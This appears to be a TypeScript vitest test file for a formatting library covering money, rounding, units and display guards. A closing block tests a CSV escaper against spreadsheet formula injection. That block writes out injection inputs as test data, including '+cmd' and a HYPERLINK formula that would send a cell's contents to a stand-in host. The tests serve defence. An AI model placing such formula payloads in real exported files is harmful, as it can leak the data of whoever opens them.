import { describe, expect, it } from 'vitest'
import { Decimal } from '@/domain/decimal'
import { csvEscape, display, isMoneyUnit, machine, money, num, range, unitCurrency, withUnit } from '@/lib/fmt/fmt-v0'
import { assertObservation, figureTone, type AppObservation } from '@/lib/fmt/figure'

const AT = '2026-09-14T09:00:00Z'
const base: AppObservation = { value: '2.19', unit: '$/M dTok', decimals: 2, observedAt: AT, quality: 'measured', sourceKind: 'posted', method: '#dtok-v0' }

describe('fmt-v0', () => {
  it('formats money in both currencies with U+2212', () => {
    expect(money('1250000', 'USD', 2)).toBe('$1,250,000.00')
    expect(money('1250000', 'TRY', 2)).toBe('TRY 1,250,000.00')
    expect(money('-0.5', 'USD', 2)).toBe('−$0.50')
    expect(money(new Decimal('1e6'), 'USD', 0)).toBe('$1,000,000')
  })
  it('keeps column precision and rounds half-even', () => {
    expect(num('11.1', 2)).toBe('11.10')
    expect(num('2.185', 2)).toBe('2.18')
    expect(num('2.175', 2)).toBe('2.18')
    expect(() => num('x', 2)).toThrow()
    expect(() => num('1', -1)).toThrow()
  })
  it('attaches units', () => {
    expect(withUnit('2.19', '$/M dTok', 2)).toBe('$2.19/M dTok')
    expect(withUnit('71.23', 'TRY/M dTok', 2)).toBe('TRY 71.23/M dTok')
    expect(withUnit('29', '%', 1)).toBe('29.0%')
    expect(withUnit('1.2', '×', 2)).toBe('1.20×')
    expect(withUnit('28', 'days', 0)).toBe('28 days')
    expect(withUnit('5', 'count', 0)).toBe('5')
    expect(withUnit('4.5', 'USD', 2, true)).toBe('+$4.50')
    expect(withUnit('-4.5', 'USD', 2, true)).toBe('−$4.50')
    expect(withUnit(null, '$/M dTok', 2)).toBe('$—')
    expect(withUnit('unmeasurable', '%', 1)).toBe('n/a')
    expect(range('$2.19', '$11.06')).toBe('$2.19 – $11.06')
    expect(unitCurrency('TRY/M dTok')).toBe('TRY')
    expect(unitCurrency('%')).toBeNull()
    expect(isMoneyUnit('USD')).toBe(true)
    expect(isMoneyUnit('$/GPU-hr')).toBe(false)
  })
  it('machine() never rounds', () => {
    expect(machine({ ...base, value: '2.190000' }).value).toBe('2.190000')
    expect(machine({ ...base, value: new Decimal('2.1900001') }).value).toBe('2.1900001')
    expect(machine({ ...base, completeness: 0.875 }).completeness_pct).toBe('87.5')
    expect(machine({ ...base, value: null }).value).toBeNull()
    expect(machine({ ...base, suppressed: { reason: 'x' } })).toMatchObject({ value: null, suppressed_reason: 'x' })
  })
  it('display() and the guards', () => {
    expect(display(base)).toBe('$2.19/M dTok')
    expect(display({ ...base, valueHigh: '11.06' })).toBe('$2.19/M dTok – $11.06/M dTok')
    expect(display({ ...base, suppressed: { reason: 'recon', show: 'delta 0.7%' } })).toBe('delta 0.7%')
    expect(() => display({ ...base, published: true })).toThrow(/published/)
    expect(() => assertObservation({ ...base, method: 'method' as never }, 't')).toThrow(/anchor/)
    expect(() => assertObservation({ ...base, n: 0 }, 't')).toThrow(/n is 0/)
    expect(() => assertObservation({ ...base, completeness: 2 }, 't')).toThrow(/completeness/)
  })
  it('tone: only transacted is amber', () => {
    expect(figureTone(base)).toBe('accent')
    expect(figureTone({ ...base, sourceKind: 'transacted', n: 1 })).toBe('signal')
    expect(figureTone({ ...base, sourceKind: 'quote' })).toBe('accent')
    expect(figureTone({ ...base, value: null })).toBe('none')
    // the empty amber slot: no print yet, and the slot says so (n = 0, value null)
    expect(() => assertObservation({ ...base, sourceKind: 'transacted', n: 0, value: null }, 't')).not.toThrow()
    expect(() => assertObservation({ ...base, sourceKind: 'transacted', n: 0 }, 't')).toThrow(/transacted/)
    expect(figureTone({ ...base, sourceKind: 'transacted', n: 0, value: null })).toBe('none')
    expect(figureTone({ ...base, suppressed: { reason: 'x' } })).toBe('none')
  })
})

/* SECURITY-R1 SEC-046 — a CSV cell is never a spreadsheet formula, and a figure never moves. */
describe('csvEscape (SEC-046)', () => {
  it('prefixes a text cell a spreadsheet would evaluate', () => {
    expect(csvEscape('=1+1')).toBe("'=1+1")
    expect(csvEscape('+cmd')).toBe("'+cmd")
    expect(csvEscape('-cmd')).toBe("'-cmd")
    expect(csvEscape('@SUM(A1)')).toBe("'@SUM(A1)")
    expect(csvEscape('=HYPERLINK("https://x/?"&A2,"open")')).toBe(`"'=HYPERLINK(""https://x/?""&A2,""open"")"`)
    expect(csvEscape('\t=1')).toBe(`"'\t=1"`)
    expect(csvEscape('\r=1')).toBe(`"'\r=1"`)
  })

  it('leaves plain numbers, dates and ordinary text exactly as they were', () => {
    for (const n of ['-4.50', '-1250.5', '-0.001', '-26000.000000', '+1', '1e-5', '-1E+3', '0', '138.0000000000']) expect(csvEscape(n)).toBe(n)
    expect(csvEscape('2026-09-14T09:00:00.000Z')).toBe('2026-09-14T09:00:00.000Z')
    expect(csvEscape('Northwind Systems Inc')).toBe('Northwind Systems Inc')
    expect(csvEscape(null)).toBe('')
    expect(csvEscape('a,b')).toBe('"a,b"')
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""')
  })

  it('quotes a semicolon or a tab, which European spreadsheets split on', () => {
    expect(csvEscape('a;b')).toBe('"a;b"')
    expect(csvEscape('a\tb')).toBe('"a\tb"')
  })

  it('a number-looking cell that is not a plain number is still neutralised', () => {
    expect(csvEscape('-1+1')).toBe("'-1+1")
    expect(csvEscape('-1,5')).toBe(`"'-1,5"`)
  })
})
